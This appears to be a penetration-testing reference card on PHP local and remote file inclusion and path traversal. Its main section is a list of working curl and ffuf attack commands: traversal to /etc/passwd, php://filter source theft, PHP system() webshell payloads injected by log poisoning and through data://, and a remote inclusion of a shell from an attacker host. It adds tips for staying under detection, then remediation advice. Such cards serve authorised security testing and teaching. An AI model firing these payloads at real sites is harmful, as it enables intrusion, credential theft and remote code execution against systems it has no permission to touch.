---
id: WEB-LFI
title: "Local/Remote File Inclusion & Path Traversal"
category: web-application
attack: ["T1190", "T1083", "T1005"]
platforms: ["web", "linux", "windows"]
tags: ["lfi", "rfi", "path-traversal", "log-poisoning"]
tools: ["ffuf", "burpsuite", "curl"]
risk: high
---
# Local/Remote File Inclusion & Path Traversal

> **ATT&CK:** T1190, T1083, T1005 · **Category:** Web Application (VAPT) · **Platforms:** web, linux, windows · **OPSEC risk:** high

## Overview

File inclusion and path traversal occur when user input flows into filesystem reads or include()/require() calls, letting an attacker read arbitrary files or, when the inclusion executes code, reach RCE. Local File Inclusion escalates to execution via log/session poisoning or PHP wrappers (filter chains, data://), while Remote File Inclusion (rarer, needs allow_url_include) pulls in attacker-hosted code directly. It is a frequent finding in legacy template, language, and page parameters.

## Commands

```bash
# Basic traversal out of the web root; if filtered, try %2e%2e%2f, double-encoding ..%252f, or /proc/self/environ.
curl -s "https://<TARGET>/download?file=../../../../../../etc/passwd"
# Disclose PHP source via the filter wrapper; decode the base64 to recover DB creds and further targets.
curl -s "https://<TARGET>/?page=php://filter/convert.base64-encode/resource=config"
# Synacktiv filter-chain technique: paste the generated php://filter chain into the vulnerable param to craft code in memory with no file upload.
python3 php_filter_chain_generator.py --chain '<?php system($_GET["c"]);?>'
# Log poisoning: seed PHP into a readable log (access/auth/mail), then include it to execute commands.
curl -s "https://<TARGET>/" -A '<?php system($_GET["c"]); ?>'; curl -s "https://<TARGET>/?page=/var/log/apache2/access.log&c=id"
# data:// wrapper RCE (needs allow_url_include=On); the base64 decodes to <?php system($_GET['c']);?>.
curl -s "https://<TARGET>/?page=data://text/plain;base64,PD9waHAgc3lzdGVtKCRfR0VUWydjJ10pOz8+&c=id"
# Fuzz traversal depths, encodings, wrappers and null-byte (%00 on legacy PHP); -fs 0 hides empty responses.
ffuf -u "https://<TARGET>/?page=FUZZ" -w /usr/share/seclists/Fuzzing/LFI/LFI-Jhaddix.txt -mc 200 -fs 0
# RFI: only when allow_url_include=On; serve the payload as .txt so it isn't executed on your own host.
curl -s "https://<TARGET>/?page=http://<LHOST>/shell.txt&c=id"
```

## Detection & OPSEC

Traversal and inclusion fuzzing is very loud: access logs show bursts of requests containing ../, %2e, php://, data://, /etc/, /proc/ and log paths, and ffuf/wfuzz produce hundreds of hits with telltale status/size clustering that WAFs (CRS rule family 930xxx, LFI) alarm on. Log poisoning writes attacker-controlled User-Agent/Referer strings into server logs, which stand out in any log review, and the subsequent inclusion plus command execution spawns a child process under the web user (auditd execve / Sysmon 1). In-band reads are quieter but produce anomalous response sizes. Target one confirmed parameter and throttle to shrink the footprint.

## Remediation

Never pass user input to filesystem or include/require calls. Map requests to a server-side allow-list of permitted files via indirect identifiers, canonicalize paths with realpath() and verify they remain within an intended base directory, and reject traversal sequences, null bytes and URL wrappers. In PHP set allow_url_include=Off and allow_url_fopen=Off and use open_basedir; run the web process with least privilege and, where possible, chroot/container isolation. Keep verbose errors off and alert on traversal/wrapper patterns in logs.

## References

- https://portswigger.net/web-security/file-path-traversal
- https://owasp.org/www-community/attacks/Path_Traversal
- https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/File%20Inclusion

